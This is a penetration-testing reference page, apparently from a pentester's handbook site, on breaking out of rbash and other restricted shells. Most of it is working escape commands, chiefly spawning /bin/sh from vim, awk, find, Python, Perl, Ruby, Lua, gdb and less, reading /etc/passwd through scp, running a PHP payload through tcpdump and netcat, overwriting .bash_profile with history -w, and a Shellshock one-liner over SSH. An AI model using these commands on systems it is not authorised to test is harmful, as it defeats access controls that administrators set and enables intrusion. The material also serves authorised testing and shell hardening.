---
menu: Escape Restricted Shells
title: How to Escape from Restricted Shells
description: "Escape rbash and other restricted shells: check what is available, then use vim, less, awk, find, Python, scp, SSH or a writable startup file."
weight: 403
---

# Escape from Restricted Shells

## At a Glance

Restricted shells
limit the default available capabilities
of a regular shell
and allow only a subset of system commands.
Each one sets its own restrictions[^sans-restricted-shells].
These are the ones in Bash,
when it runs as `rbash` or with `-r`[^bash-restricted]:

- Using the `cd` command.
- Setting or unsetting the `SHELL`, `PATH`, `HISTFILE`, `ENV` or `BASH_ENV` variables.
- Command names that contain slashes.
- Filename containing a slash as an argument to the `.` and `history` built-in commands.
- Using the `-p` option of the `.` built-in command.
- Filename containing a slash as an argument to the `-p` option to the `hash` built-in command.
- Importing function definitions from the shell environment at startup.
- Parsing the value of `SHELLOPTS` from the shell environment at startup.
- Output redirection using the `>`, `>|`, `<>`, `>&`, `&>`, and `>>` operators.
- Using the `exec` built-in to replace the shell with another command.
- Adding or deleting built-in commands with the `-f` and `-d` options to the enable built-in.
- Using the `enable` built-in command to enable disabled shell built-ins.
- Specifying the `-p` option to the `command` built-in.
- Turning off restricted mode with `set +r` or `shopt -u restricted_shell`.

## Reconnaissance

The `env` command
returns information
about the current `SHELL` and `PATH`.
If it's not available,
try echoing `$0` and `$PATH`
separately.
[^0-nixcraft]

{{<note>}}
`$0` returns the name of the running process.
If used inside of a shell
it will return the name of the shell.
{{</note>}}

List the `PATH` content
to see which commands are available.
If `ls` is not available,
you can `echo *` to "glob"
the directory's content.

```sh
echo /usr/local/rbin/*
```

Built-in commands still work.
In `rbash`, `compgen` lists the available command names,
including the ones in `PATH`,
and `$(<file)` reads a file without `cat`.

```sh
compgen -c
echo "$(</etc/passwd)"
```

Research each available command
to see if there are known shell escapes associated with them.
Some of the techniques can be combined together.

## Environment Variables

Look for writable variables.
Execute `export -p` to list exported variables.
Most of the time `SHELL` and `PATH` will be `-rx`,
meaning they are read-only (`r`) and exported (`x`).
If they are writable,
simply set `SHELL` to your shell of choice,
or `PATH` to a directory with exploitable commands.

If `env` is available,
it can start another shell.
`rbash` only checks the command name,
not the arguments.

```sh
env /bin/sh
```

## Copying Files

Try to find writable directories
where you can execute commands from,
inside,
or outside your `PATH`.

{{<note>}}
If you're able
to copy a file into `PATH`,
then you'll be able
to bypass the forward-slash restriction.
{{</note>}}

```sh
cp /bin/bash ~/rbin/b
b
```

Scripts work too.
`rbash` turns off the restrictions
in the shell that [runs a script](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html).

Other ways to copy files,
or get access to them,
include mounting devices,
use programs like `scp` or `ftp`,
or create symbolic links.

## Programs

Programs that open a shell,
like `vim` or `less`,
usually take it from `$SHELL`.
If that's the restricted shell, change it first.

### Vim

#### Bash

```sh
:set shell=/bin/bash
:shell
```

#### Command execution

```sh
:set shell=/bin/bash
:! /bin/ps
```

### Mail

`$VISUAL` sets the program to invoke
when the visual editor is called.

```sh
export VISUAL=/bin/vi
mail -s "subject" user@mail.com
```
Start the visual editor with `~v` (`~~v` over SSH) and [escape VIM](#vim).

### Lynx[^lynx-doc]

```sh
lynx -editor=/bin/vi /etc/passwd
```

Or enter the options with `o`
and change the `Editor` to `/bin/vi`.
Edit the file with `e`
and [escape VIM](#vim)

### Elinks

Set `EDITOR` to `/bin/vi`.
Open a webpage
and edit a textbox.
[Escape VIM](#vim)

### AWK

```sh
awk 'BEGIN {system("/bin/sh")}'
```

### Find

```sh
find . -exec /bin/sh \; -quit
```

### SCP [^scp-pentestmonkey]

Read files with `-F`.
The parts that aren't valid SSH options
are printed in error messages,
so some lines may be missing or cut.

```sh
scp -F /etc/passwd validfile remote:
```

Run commands with `-S`.

```sh
echo '/bin/sh <&2 >&2' | tee script.sh
chmod +x script.sh
scp -S ./script.sh validfile remote:
```

{{<details "Parameters">}}
- `-F <file>`: Specifies an alternative per-user configuration file for ssh.
- `-S <program>`: Name of program to use for the encrypted connection.
{{</details>}}

### TCPDump[^tcpdump]

Use tcpdump to capture network traffic
containing a malicious script.

```sh
tcpdump -n -i any -G 1 -w capture -z /usr/bin/php -U -A udp port 8080
```
{{<details "Parameters">}}
- `-i any`: Capture on all interfaces.
- `-n`: Don't convert addresses (i.e., host addresses, port numbers, etc.) to names.
- `-G <seconds>`: Rotates the dump file specified with the `-w` option every `<seconds>` sec.
- `-w <file>`: Write  the  raw  packets to file rather than parsing and printing them out.
- `-U`: If the `-w` option is not specified, make the printed packet output `packet-buffered` (it will be written to the  standard  output).
- `-z <command> <file>`: Used in conjunction with the `-C` or `-G` options, this will make tcpdump run `<command>` where `<file>` is the savefile being closed after each rotation.
- `-A`: Print each packet (minus its link level header) in ASCII.
{{</details>}}

Send a network packet
with the PHP script.

```sh
echo "<?php system('id');?>" | nc -u {{< param "war.rhost" >}} 8080
```

When started as root,
`tcpdump` may switch to another user
before running the command.
`-Z root` prevents it.
If AppArmor is enforced,
Debian's default profile
only allows `gzip` and `bzip2` with `-z`.

### Others

Programs such as `more`,
`less`,
`ftp`,
`gdb`,
and `man` when it opens `less`,
let you run subshells.
Type `!` followed by a command.

```text
!/bin/sh
```

If it fails with `restricted`,
the program is using the restricted shell.
Start it with another one:

```sh
env SHELL=/bin/sh less /etc/passwd
```

Without `env`,
set an editor and open it from `less` with `v`,
then [escape VIM](#vim).

```sh
export VISUAL=vim
less /etc/passwd
```

`gdb` can also run Python:

```sh
gdb -q -nx -ex 'python import os; os.system("/bin/sh")'
```

## Languages

Try invoking a shell through an available language.

### Python
```sh
python3 -c 'import os; os.system("/bin/sh")'
```

### Perl
```sh
perl -e 'exec "/bin/sh";'
```

### Ruby / irb

```sh
ruby -e 'exec "/bin/sh"'
```

Inside `irb`, use `exec "/bin/sh"`.

### Lua
```sh
lua -e 'os.execute("/bin/sh")'
```

## Unrestricted Mode

Some restricted shells start
running files in an unrestricted mode
before the restricted shell is applied.
If `.bash_profile` is executed in an unrestricted mode,
and it's editable,
you'll be able to execute code and commands
without the restrictions of the shell.

### History Built-in

`history -w` writes a file without using redirection.
If the current directory is writable
and holds the startup file
that sets the restricted `PATH`,
it can replace it,
even if the file belongs to root.[^oss-sec-history]

```sh
history -c
PATH=/usr/bin:/bin
history -w .bash_profile
```

The second line fails,
but it's usually kept in the history.
Check it with `history` before writing the file.
Log in again, then run `bash`.

{{<note>}}
This replaces the whole file, so copy it first if you can.
Bash only reads the first one it finds:
`.bash_profile`, `.bash_login` or `.profile`.
{{</note>}}

## From The Outside

### Command Execution

Ask SSH to run a command
instead of opening the restricted shell.

```sh
ssh user@{{< param "war.rhost" >}} -t "sh"
```

The command still goes through the login shell,
so `/bin/sh` fails in `rbash`, because of the slashes.

### Profile

Start Bash without its startup files.
The one that sets the restricted `PATH`
is usually only read by login shells,
not when SSH runs a command.

```sh
ssh user@{{< param "war.rhost" >}} -t "bash --noprofile --norc"
```

### Shellshock

Only works on unpatched versions of Bash, up to 4.3
([CVE-2014-6271](https://nvd.nist.gov/vuln/detail/CVE-2014-6271)),
when SSH is set to force a command.

```sh
ssh user@{{< param "war.rhost" >}} -t '() { :; }; /bin/bash'
```

## Miscellaneous

### Output Redirection

Since redirection operators (`>` or `>>`)
are usually restricted,
the `tee` command can help you
redirect the output of,
for example,
the `echo` command.

```sh
echo '#!/usr/bin/env bash' | tee script.sh
echo '# Your code' | tee -a script.sh
```
## Further Reading

- [GTFOBins](https://gtfobins.github.io/)

[^scp-pentestmonkey]: “Breaking out of Rbash Using Scp.” Pentestmonkey | Taking the Monkey Work out of Pentesting, http://pentestmonkey.net/blog/rbash-scp.
[^0-nixcraft]: “$0 - Linux Shell Scripting Tutorial - A Beginner’s Handbook.” NixCraft – Bash Shell Scripting Directory, https://bash.cyberciti.biz/guide/$0.
[^bash-restricted]: “The Restricted Shell.” Bash Reference Manual, https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html.
[^oss-sec-history]: “Clarification: Rbash Escape via History Built-Ins.” Oss-Sec, https://seclists.org/oss-sec/2026/q1/122.
[^sans-restricted-shells]: Wright, Joshua. “SANS Penetration Testing | Escaping Restricted Linux Shells.” SANS Institute.
[^lynx-doc]: “Lynx Users Guide.” LYNX – The Text Web-Browser, https://lynx.invisible-island.net/lynx_help/Lynx_users_guide.html#LocalSource.
[^tcpdump]: “How to Break out of Restricted Shells with Tcpdump.” Insinuator.Net, https://insinuator.net/2019/07/how-to-break-out-of-restricted-shells-with-tcpdump/.
